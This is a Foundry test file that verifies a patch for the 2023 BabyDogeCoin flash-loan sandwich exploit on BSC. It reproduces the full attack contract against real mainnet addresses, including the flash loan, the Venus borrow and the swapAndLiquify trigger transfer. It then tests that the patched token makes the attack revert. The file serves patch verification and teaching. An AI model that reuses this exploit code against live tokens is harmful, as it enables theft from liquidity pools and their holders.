// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the BabyDogeCoin sandwich (June 2023, BSC).
//
// The fix (patch/fix.diff): CoinToken._transfer only runs swapAndLiquify() when the
// PancakeSwap pair has not been traded yet in the current block
// (getReserves().blockTimestampLast != block.timestamp). A price pushed in the same
// block (or transaction) is never the price the token sells at; the sell waits for a
// later block. The patched runtime in patch/runtime/<address>.hex is the patched
// source (patch/src/CoinToken.sol) compiled with the on-chain contract's exact
// compiler settings, immutables carried over; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in
// "Patched" mode.
//
// Run: _shared/run_poc.sh 2023-06-BabyDogeCoin02_exp --match-path test/BabyDogeCoin02_patch.sol -vv

interface IFeeFreeRouterP {
    function addLiquidity(
        address tokenA,
        address tokenB,
        uint256 amountADesired,
        uint256 amountBDesired,
        uint256 amountAMin,
        uint256 amountBMin,
        address to,
        uint256 deadline
    ) external returns (uint256 amountA, uint256 amountB, uint256 liquidity);
    function removeLiquidity(
        address tokenA,
        address tokenB,
        uint256 liquidity,
        uint256 amountAMin,
        uint256 amountBMin,
        address to,
        uint256 deadline
    ) external returns (uint256 amountA, uint256 amountB);
}

interface IBabyDogeCoinP is IERC20 {
    function numTokensSellToAddToLiquidity() external view returns (uint256);
}

interface IPairReserves {
    function getReserves() external view returns (uint112 reserve0, uint112 reserve1, uint32 blockTimestampLast);
    function token0() external view returns (address);
}

/// The DeFiHackLabs attack from test/BabyDogeCoin02_exp.sol, moved unchanged into its
/// own contract so it can run against both versions.
contract BabyDogeSandwichP {
    IERC20 constant BUSD = IERC20(0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56);
    IERC20 constant USDT = IERC20(0x55d398326f99059fF775485246999027B3197955);
    IWBNB constant WBNB = IWBNB(payable(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c));
    IBabyDogeCoinP constant BabyDogeCoin = IBabyDogeCoinP(0xc748673057861a797275CD8A068AbB95A902e8de);
    Uni_Pair_V3 constant pool = Uni_Pair_V3(0x4f3126d5DE26413AbDCF6948943FB9D0847d9818);
    ICErc20Delegate constant vUSDT = ICErc20Delegate(0xfD5840Cd36d94D7229439859C0112a4185BC0255);
    ICErc20Delegate constant vBUSD = ICErc20Delegate(0x95c78222B3D6e262426483D42CfA53685A67Ab9D);
    crETH constant vBNB = crETH(0xA07c5b74C9B40447a954e1466938b865b6BBea36);
    Uni_Router_V2 constant BabyDogeRouter = Uni_Router_V2(0xC9a0F685F39d05D835c369036251ee3aEaaF3c47);
    Uni_Router_V2 constant Router = Uni_Router_V2(0x10ED43C718714eb63d5aA57B78B54704E256024E);
    IFeeFreeRouterP constant FeeFreeRouter = IFeeFreeRouterP(0x9869674E80D632F93c338bd398408273D20a6C8e);
    IUnitroller constant Unitroller = IUnitroller(0xfD36E2c2a6789Db23113685031d7F16329158384);
    ISimplePriceOracle constant VenusChainlinkOracle = ISimplePriceOracle(0xd8B6dA2bfEC71D684D3E2a2FC9492dDad5C3787F);
    address constant PancakePair = 0xc736cA3d9b1E90Af4230BD8F9626528B3D4e0Ee0;
    address constant BabyDogeRouterPair = 0x0536c8b0c3685b6e3C62A7b5c4E8b83f938f12D1;
    uint256 borrowAmount;
    uint256 USDTFlashLoanAmount;
    uint256 BUSDFlashLoanAmount;

    function run() external payable {
        init();
        AddBabyDogeCoinWBNBLiquidity();
        exploit();
    }

    function init() internal {
        USDT.approve(address(vUSDT), type(uint256).max);
        BUSD.approve(address(vBUSD), type(uint256).max);
        address[] memory cTokens = new address[](3);
        cTokens[0] = address(vUSDT);
        cTokens[1] = address(vBUSD);
        cTokens[2] = address(vBNB);
        Unitroller.enterMarkets(cTokens);
    }

    function AddBabyDogeCoinWBNBLiquidity() internal {
        address[] memory path = new address[](2);
        path[0] = address(WBNB);
        path[1] = address(BabyDogeCoin);
        BabyDogeRouter.swapExactETHForTokensSupportingFeeOnTransferTokens{value: 0.005 ether}(
            1, path, address(this), block.timestamp
        );
        WBNB.deposit{value: 0.005 ether}();
        WBNB.approve(address(FeeFreeRouter), WBNB.balanceOf(address(this)));
        BabyDogeCoin.approve(address(FeeFreeRouter), BabyDogeCoin.balanceOf(address(this)));
        FeeFreeRouter.addLiquidity(
            address(BabyDogeCoin),
            address(WBNB),
            BabyDogeCoin.balanceOf(address(this)) - 10_000 * 1e9,
            WBNB.balanceOf(address(this)),
            0,
            0,
            address(this),
            block.timestamp
        );
        IERC20(BabyDogeRouterPair).approve(address(FeeFreeRouter), IERC20(BabyDogeRouterPair).balanceOf(address(this)));
    }

    function exploit() internal {
        pool.flash(address(this), USDT.balanceOf(address(pool)), BUSD.balanceOf(address(pool)), new bytes(0));
    }

    function pancakeV3FlashCallback(uint256 amount0, uint256 amount1, bytes calldata) external {
        borrowBNB();
        swapWBNBToBabyDogeCoinByBabyDogeRouterPair();
        Sandwich();
        swapBabyDogeCoinToWBNBByBabyDogeRouterPair();
        repayFlashLoan(amount0, amount1);
    }

    function borrowBNB() internal {
        USDTFlashLoanAmount = USDT.balanceOf(address(this));
        BUSDFlashLoanAmount = BUSD.balanceOf(address(this));
        vUSDT.mint(USDT.balanceOf(address(this)));
        vBUSD.mint(BUSD.balanceOf(address(this)));
        (, uint256 AccountLiquidity,) = Unitroller.getAccountLiquidity(address(this));
        uint256 UnderlyingPrice = VenusChainlinkOracle.getUnderlyingPrice(address(vBNB));
        borrowAmount = (AccountLiquidity * 1e18 / UnderlyingPrice) * 9999 / 10_000;
        vBNB.borrow(borrowAmount);
    }

    function swapWBNBToBabyDogeCoinByBabyDogeRouterPair() internal {
        address[] memory path = new address[](2);
        path[0] = address(WBNB);
        path[1] = address(BabyDogeCoin);
        uint256 swapAmount =
            BabyDogeCoin.numTokensSellToAddToLiquidity() - BabyDogeCoin.balanceOf(address(BabyDogeCoin)) - 1e12;
        uint256[] memory amountIns = BabyDogeRouter.getAmountsIn(swapAmount, path);
        WBNB.deposit{value: address(this).balance}();
        WBNB.approve(address(BabyDogeRouter), amountIns[0]);
        BabyDogeRouter.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            amountIns[0], 0, path, address(FeeFreeRouter), block.timestamp
        );
        FeeFreeRouter.removeLiquidity(
            address(BabyDogeCoin), address(WBNB), 1e9, 0, 0, address(BabyDogeCoin), block.timestamp
        );
        WBNB.approve(address(BabyDogeRouter), WBNB.balanceOf(address(this)));
        BabyDogeRouter.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            WBNB.balanceOf(address(this)), 0, path, address(FeeFreeRouter), block.timestamp
        );
        FeeFreeRouter.removeLiquidity(address(BabyDogeCoin), address(WBNB), 1e9, 0, 0, PancakePair, block.timestamp);
    }

    function Sandwich() internal {
        address[] memory path = new address[](2);
        path[0] = address(BabyDogeCoin);
        path[1] = address(WBNB);
        BabyDogeCoin.approve(address(Router), 1);
        Router.swapExactTokensForTokensSupportingFeeOnTransferTokens(1, 1, path, address(this), block.timestamp);

        uint256 transferAmount =
            BabyDogeCoin.numTokensSellToAddToLiquidity() - BabyDogeCoin.balanceOf(address(BabyDogeCoin));
        BabyDogeCoin.transfer(address(BabyDogeCoin), transferAmount);
        BabyDogeCoin.transfer(address(this), 1); // the trigger: swapAndLiquify with amountOutMin = 0

        path[0] = address(WBNB);
        path[1] = address(BabyDogeCoin);
        WBNB.approve(address(Router), WBNB.balanceOf(address(this)));
        Router.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            WBNB.balanceOf(address(this)), 1, path, address(FeeFreeRouter), block.timestamp
        );
        FeeFreeRouter.removeLiquidity(
            address(BabyDogeCoin), address(WBNB), 1e9, 0, 0, address(BabyDogeRouterPair), block.timestamp
        );
    }

    function swapBabyDogeCoinToWBNBByBabyDogeRouterPair() internal {
        address[] memory path = new address[](2);
        path[0] = address(BabyDogeCoin);
        path[1] = address(WBNB);
        BabyDogeCoin.approve(address(BabyDogeRouter), 1);
        BabyDogeRouter.swapExactTokensForTokensSupportingFeeOnTransferTokens(1, 1, path, address(this), block.timestamp);
    }

    function repayFlashLoan(uint256 amount0, uint256 amount1) internal {
        WBNB.withdraw(borrowAmount);
        vBNB.repayBorrow{value: address(this).balance}();
        vUSDT.redeemUnderlying(USDTFlashLoanAmount);
        vBUSD.redeemUnderlying(BUSDFlashLoanAmount);
        USDT.transfer(address(pool), USDTFlashLoanAmount);
        BUSD.transfer(address(pool), BUSDFlashLoanAmount);
        WBNB.approve(address(Router), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(WBNB);
        path[1] = address(USDT);
        Router.swapTokensForExactTokens(amount0, type(uint256).max, path, address(pool), block.timestamp);
        path[1] = address(BUSD);
        Router.swapTokensForExactTokens(amount1, type(uint256).max, path, address(pool), block.timestamp);
    }

    receive() external payable {}
}

contract BabyDogeCoin02PatchTest is Test {
    IWBNB constant WBNB = IWBNB(payable(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c));
    IBabyDogeCoinP constant TOKEN = IBabyDogeCoinP(0xc748673057861a797275CD8A068AbB95A902e8de);
    Uni_Router_V2 constant ROUTER = Uni_Router_V2(0x10ED43C718714eb63d5aA57B78B54704E256024E);
    address constant PANCAKE_PAIR = 0xc736cA3d9b1E90Af4230BD8F9626528B3D4e0Ee0;
    address constant BABYDOGE_ROUTER_PAIR = 0x0536c8b0c3685b6e3C62A7b5c4E8b83f938f12D1;
    string constant PATCHED_RUNTIME = "patch/runtime/0xc748673057861a797275cd8a068abb95a902e8de.hex";

    event SwapAndLiquify(uint256 tokensSwapped, uint256 ethReceived, uint256 tokensIntoLiqudity);

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 29_295_010);
        vm.label(address(TOKEN), "BabyDogeCoin");
        vm.label(address(WBNB), "WBNB");
        vm.label(PANCAKE_PAIR, "PancakePair");
        vm.label(BABYDOGE_ROUTER_PAIR, "BabyDogeRouterPair");
    }

    function _applyPatch() internal {
        vm.etch(address(TOKEN), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _pairWbnbReserve() internal view returns (uint256) {
        (uint112 r0, uint112 r1,) = IPairReserves(PANCAKE_PAIR).getReserves();
        return IPairReserves(PANCAKE_PAIR).token0() == address(WBNB) ? r0 : r1;
    }

    function _deployAttacker() internal returns (BabyDogeSandwichP attacker) {
        attacker = new BabyDogeSandwichP();
        vm.deal(address(this), 0.01 ether);
    }

    /// Control: on the original code the sandwich nets ~441.9 WBNB.
    function test_vulnerable_sandwichExtractsWbnb() public {
        BabyDogeSandwichP attacker = _deployAttacker();
        attacker.run{value: 0.01 ether}();
        uint256 profit = WBNB.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker WBNB", profit, 18);
        assertGt(profit, 400 ether, "the vulnerable token should be sandwiched");
    }

    /// The patched token: the same attack. The 1-wei trigger transfer no longer sells
    /// the token's 105,000-token half into the pool the attacker just crashed, so the
    /// round trip cannot repay the Venus borrow and the whole transaction reverts.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 tokenBalBefore = TOKEN.balanceOf(address(TOKEN));
        uint256 pairWbnbBefore = _pairWbnbReserve();
        BabyDogeSandwichP attacker = _deployAttacker();

        // WBNB.withdraw(borrowAmount) fails (WBNB's require has no message): the
        // attacker holds ~99,354.7 WBNB against a 99,463.3 WBNB Venus borrow.
        vm.expectRevert(bytes(""));
        attacker.run{value: 0.01 ether}();

        emit log_named_decimal_uint("patched: attacker WBNB", WBNB.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: token's own BABYDOGE (unchanged)", TOKEN.balanceOf(address(TOKEN)), 9);
        emit log_named_decimal_uint("patched: Pancake pair WBNB reserve (unchanged)", _pairWbnbReserve(), 18);
        assertEq(WBNB.balanceOf(address(attacker)), 0, "attacker keeps nothing");
        assertEq(TOKEN.balanceOf(address(TOKEN)), tokenBalBefore, "the token did not sell into the crashed pool");
        assertEq(_pairWbnbReserve(), pairWbnbBefore, "the pool keeps its WBNB");
    }

    /// Honest flow on the patched token: once the pair has been traded in a block, a
    /// transfer leaves the auto-liquify for later; in the next block the next transfer
    /// runs swapAndLiquify at the market price.
    function test_patched_liquifyWaitsForNextBlockThenSellsAtMarket() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        uint256 threshold = TOKEN.numTokensSellToAddToLiquidity();

        // Give alice some BABYDOGE and top the token's own balance up past the threshold
        // (the token starts just under it at the fork block).
        vm.startPrank(BABYDOGE_ROUTER_PAIR);
        TOKEN.transfer(alice, 1e21);
        TOKEN.transfer(address(TOKEN), 2e22);
        vm.stopPrank();
        uint256 contractBal = TOKEN.balanceOf(address(TOKEN));
        assertGe(contractBal, threshold, "token holds enough to liquify");

        // Bob buys BABYDOGE on the Pancake pair: the pair is now traded in this block.
        vm.deal(bob, 1 ether);
        address[] memory path = new address[](2);
        path[0] = address(WBNB);
        path[1] = address(TOKEN);
        vm.prank(bob);
        ROUTER.swapExactETHForTokensSupportingFeeOnTransferTokens{value: 1 ether}(0, path, bob, block.timestamp);

        // Same block: alice's transfer goes through, the liquify waits.
        vm.prank(alice);
        TOKEN.transfer(bob, 1e9);
        assertGe(TOKEN.balanceOf(address(TOKEN)), contractBal, "no sell in the block the pair was traded");

        // Next block: the next transfer sells half of the threshold at the market quote.
        vm.roll(block.number + 1);
        vm.warp(block.timestamp + 3);
        uint256 half = threshold / 2;
        path[0] = address(TOKEN);
        path[1] = address(WBNB);
        uint256 quote = ROUTER.getAmountsOut(half, path)[1];
        vm.expectEmit(false, false, false, true, address(TOKEN));
        emit SwapAndLiquify(half, quote, threshold - half);
        vm.prank(alice);
        TOKEN.transfer(bob, 1e9);
        emit log_named_decimal_uint("patched: BNB received for the half (= market quote)", quote, 18);
        assertLt(TOKEN.balanceOf(address(TOKEN)), contractBal, "the deferred liquify ran");
    }
}
